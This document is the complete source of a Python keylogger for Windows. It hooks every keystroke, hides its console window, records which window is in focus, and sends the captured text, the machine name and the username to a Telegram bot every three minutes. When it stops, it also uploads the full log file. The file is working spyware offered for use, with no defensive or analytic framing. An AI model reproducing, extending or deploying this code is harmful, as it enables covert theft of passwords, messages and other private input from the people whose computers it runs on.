# keylogger_v2_telegram.py - Keylogger with Telegram integration (3 minute intervals)

import os
import sys
import time
import ctypes
import json
import threading
import requests
from ctypes import wintypes, byref, POINTER, c_int, c_uint, c_void_p, c_bool, c_byte, c_ushort
from ctypes import windll, WINFUNCTYPE
import atexit
import base64
import codecs

# ===== TELEGRAM CONFIGURATION - EDIT THESE =====
TELEGRAM_BOT_TOKEN = "1234567890:ABCdefGHIjklMNOpqrsTUVwxyz"  # Get from @BotFather
TELEGRAM_CHAT_ID = "76543212"      # Get from @userinfobot
# ===============================================

# Windows API constants
WH_KEYBOARD_LL = 13
WM_KEYDOWN = 0x0100
WM_SYSKEYDOWN = 0x0104
WM_KEYUP = 0x0101
SW_HIDE = 0

# Virtual key codes
VK_SHIFT = 0x10
VK_CONTROL = 0x11
VK_MENU = 0x12
VK_CAPITAL = 0x14
VK_BACK = 0x08
VK_TAB = 0x09
VK_RETURN = 0x0D
VK_ESCAPE = 0x1B
VK_SPACE = 0x20

class KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("vkCode", c_uint),
        ("scanCode", c_uint),
        ("flags", c_uint),
        ("time", c_uint),
        ("dwExtraInfo", c_void_p)
    ]

HOOKPROC = WINFUNCTYPE(c_int, c_int, c_int, POINTER(KBDLLHOOKSTRUCT))

class TelegramKeylogger:
    def __init__(self):
        self.running = True
        self.shift = False
        self.caps = False
        self.ctrl = False
        self.alt = False
        
        # Log file
        if getattr(sys, 'frozen', False):
            self.log_file = os.path.join(os.path.dirname(sys.executable), 'keylogger.txt')
        else:
            self.log_file = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'keylogger.txt')
        
        # Buffer for sending to Telegram
        self.buffer = []
        self.last_send = time.time()
        self.send_interval = 180  # 3 minutes (180 seconds)
        
        # Track last window
        self.last_window = ""
        self.key_count = 0
        
        # Initialize log file
        try:
            with open(self.log_file, 'w', encoding='utf-8') as f:
                f.write("="*60 + "\n")
                f.write(f"KEYLOGGER V2 - Started {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write("="*60 + "\n\n")
        except:
            self.log_file = os.path.join(os.environ.get('TEMP', 'C:\\Temp'), 'keylogger.txt')
            with open(self.log_file, 'w', encoding='utf-8') as f:
                f.write("="*60 + "\n")
                f.write(f"KEYLOGGER V2 - Started {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write("="*60 + "\n\n")
        
        # Windows API
        self.user32 = windll.user32
        self.kernel32 = windll.kernel32
        
        # Hook
        self.hook = None
        self.keyboard_state = (c_byte * 256)()
        self.hook_proc = HOOKPROC(self.keyboard_callback)
        
        # Hide console
        self.hide_console()
        atexit.register(self.cleanup)
        
        # Start Telegram sender thread
        self.sender_thread = threading.Thread(target=self.telegram_sender_loop, daemon=True)
        self.sender_thread.start()
        
        # Send startup message
        self.send_telegram_message(f"🟢 KEYLOGGER V2 STARTED\nSystem: {os.environ.get('COMPUTERNAME', 'Unknown')}\nUser: {os.environ.get('USERNAME', 'Unknown')}")
        
    def hide_console(self):
        try:
            hwnd = self.kernel32.GetConsoleWindow()
            if hwnd:
                self.user32.ShowWindow(hwnd, SW_HIDE)
                self.kernel32.FreeConsole()
        except:
            pass
    
    def cleanup(self):
        self.stop()
    
    def get_active_window(self):
        try:
            hwnd = self.user32.GetForegroundWindow()
            length = self.user32.GetWindowTextLengthW(hwnd)
            buffer = ctypes.create_unicode_buffer(length + 1)
            self.user32.GetWindowTextW(hwnd, buffer, length + 1)
            return buffer.value or "Unknown Window"
        except:
            return "Unknown"
    
    def get_key_name(self, vk_code, scan_code, flags):
        try:
            self.user32.GetKeyboardState(ctypes.byref(self.keyboard_state))
            self.keyboard_state[VK_SHIFT] = 0x80 if self.shift else 0
            self.keyboard_state[VK_CAPITAL] = 0x01 if self.caps else 0
            
            ascii_code = c_ushort(0)
            result = self.user32.ToAscii(
                vk_code, 
                scan_code, 
                ctypes.byref(self.keyboard_state), 
                ctypes.byref(ascii_code), 
                0
            )
            
            if result > 0:
                char = chr(ascii_code.value & 0xFFFF)
                if char == '\r':
                    return '\n'
                elif char == '\x08':
                    return '[BACKSPACE]'
                elif char == '\t':
                    return '[TAB]'
                elif char == '\x1b':
                    return '[ESC]'
                return char
        except:
            pass
        
        special = {
            VK_BACK: '[BACKSPACE]',
            VK_TAB: '[TAB]',
            VK_RETURN: '\n',
            VK_ESCAPE: '[ESC]',
            VK_SPACE: ' ',
            0x25: '[LEFT]', 0x26: '[UP]', 0x27: '[RIGHT]', 0x28: '[DOWN]',
            0x2E: '[DELETE]', 0x24: '[HOME]', 0x23: '[END]', 0x21: '[PGUP]', 0x22: '[PGDN]',
            0x5B: '[WIN]', 0x5C: '[WIN]'
        }
        
        if vk_code in special:
            return special[vk_code]
        
        return f'[VK_{vk_code:X}]'
    
    def write_log(self, text):
        try:
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(text)
        except:
            pass
    
    def keyboard_callback(self, nCode, wParam, lParam):
        if nCode >= 0 and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
            hook_struct = ctypes.cast(lParam, POINTER(KBDLLHOOKSTRUCT)).contents
            vk_code = hook_struct.vkCode
            
            if vk_code == VK_SHIFT:
                self.shift = True
                return self.user32.CallNextHookEx(self.hook, nCode, wParam, lParam)
            elif vk_code == VK_CONTROL:
                self.ctrl = True
                return self.user32.CallNextHookEx(self.hook, nCode, wParam, lParam)
            elif vk_code == VK_MENU:
                self.alt = True
                return self.user32.CallNextHookEx(self.hook, nCode, wParam, lParam)
            elif vk_code == VK_CAPITAL:
                self.caps = not self.caps
                return self.user32.CallNextHookEx(self.hook, nCode, wParam, lParam)
            
            key = self.get_key_name(vk_code, hook_struct.scanCode, hook_struct.flags)
            
            window = self.get_active_window()
            if window != self.last_window:
                self.last_window = window
                window_change = f"\n[WINDOW: {window}]\n"
                self.write_log(window_change)
                self.buffer.append(window_change)
            
            self.write_log(key)
            self.buffer.append(key)
            self.key_count += 1
        
        elif nCode >= 0 and wParam == WM_KEYUP:
            hook_struct = ctypes.cast(lParam, POINTER(KBDLLHOOKSTRUCT)).contents
            vk_code = hook_struct.vkCode
            if vk_code == VK_SHIFT:
                self.shift = False
            elif vk_code == VK_CONTROL:
                self.ctrl = False
            elif vk_code == VK_MENU:
                self.alt = False
        
        return self.user32.CallNextHookEx(self.hook, nCode, wParam, lParam)
    
    def send_telegram_message(self, message):
        """Send a message to Telegram"""
        if not TELEGRAM_BOT_TOKEN or TELEGRAM_BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
            return False
        
        try:
            # Split long messages
            if len(message) > 4000:
                parts = [message[i:i+4000] for i in range(0, len(message), 4000)]
                for part in parts:
                    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
                    payload = {
                        'chat_id': TELEGRAM_CHAT_ID,
                        'text': part,
                        'parse_mode': 'HTML'
                    }
                    requests.post(url, data=payload, timeout=10)
                return True
            else:
                url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
                payload = {
                    'chat_id': TELEGRAM_CHAT_ID,
                    'text': message,
                    'parse_mode': 'HTML'
                }
                response = requests.post(url, data=payload, timeout=10)
                return response.status_code == 200
        except:
            return False
    
    def send_file_to_telegram(self, file_path):
        """Send a file to Telegram"""
        if not TELEGRAM_BOT_TOKEN or TELEGRAM_BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
            return False
        
        try:
            url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendDocument"
            with open(file_path, 'rb') as f:
                files = {'document': (os.path.basename(file_path), f)}
                data = {'chat_id': TELEGRAM_CHAT_ID}
                response = requests.post(url, files=files, data=data, timeout=30)
                return response.status_code == 200
        except:
            return False
    
    def send_buffer(self):
        """Send buffered keystrokes to Telegram"""
        if not self.buffer:
            return
        
        # Join buffer into a message
        message = ''.join(self.buffer)
        
        # Add header
        timestamp = time.strftime('%Y-%m-%d %H:%M:%S')
        full_message = f"📝 <b>Keystrokes Logged</b>\n🕐 {timestamp}\n{'-'*40}\n{message}"
        
        # Send to Telegram
        if self.send_telegram_message(full_message):
            self.buffer = []
            self.last_send = time.time()
    
    def telegram_sender_loop(self):
        """Background thread to send buffered keystrokes every 3 minutes"""
        while self.running:
            time.sleep(30)  # Check every 30 seconds
            
            # Send if buffer has content and 3 minutes have passed
            if self.buffer and (time.time() - self.last_send) >= self.send_interval:
                self.send_buffer()
    
    def start(self):
        """Start the keylogger"""
        self.hook = self.user32.SetWindowsHookExW(
            WH_KEYBOARD_LL,
            self.hook_proc,
            None,
            0
        )
        
        if not self.hook:
            return False
        
        # Message loop
        msg = wintypes.MSG()
        while self.running:
            ret = self.user32.GetMessageW(byref(msg), None, 0, 0)
            if ret == -1 or ret == 0:
                break
            self.user32.TranslateMessage(byref(msg))
            self.user32.DispatchMessageW(byref(msg))
        
        return True
    
    def stop(self):
        """Stop the keylogger and send final data"""
        self.running = False
        
        # Send remaining buffer
        if self.buffer:
            self.send_buffer()
        
        # Send the log file
        if os.path.exists(self.log_file):
            self.send_file_to_telegram(self.log_file)
        
        # Send stop message
        self.send_telegram_message(f"🔴 KEYLOGGER STOPPED\nTotal keys logged: {self.key_count}\nTime: {time.strftime('%Y-%m-%d %H:%M:%S')}")
        
        # Stop hooks
        if self.hook:
            try:
                self.user32.UnhookWindowsHookEx(self.hook)
            except:
                pass
            self.hook = None
        
        # Add footer to log file
        try:
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(f"\n\n{'='*60}\n")
                f.write(f"STOPPED - {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Total keys logged: {self.key_count}\n")
                f.write("="*60 + "\n")
        except:
            pass

def main():
    try:
        if ctypes.windll.shell32.IsUserAnAdmin() == 0:
            ctypes.windll.user32.MessageBoxW(0, 
                "Please run as Administrator!\nRight-click -> Run as administrator",
                "Keylogger Error", 0x10)
            return
    except:
        pass
    
    logger = TelegramKeylogger()
    logger.start()

if __name__ == "__main__":
    main()
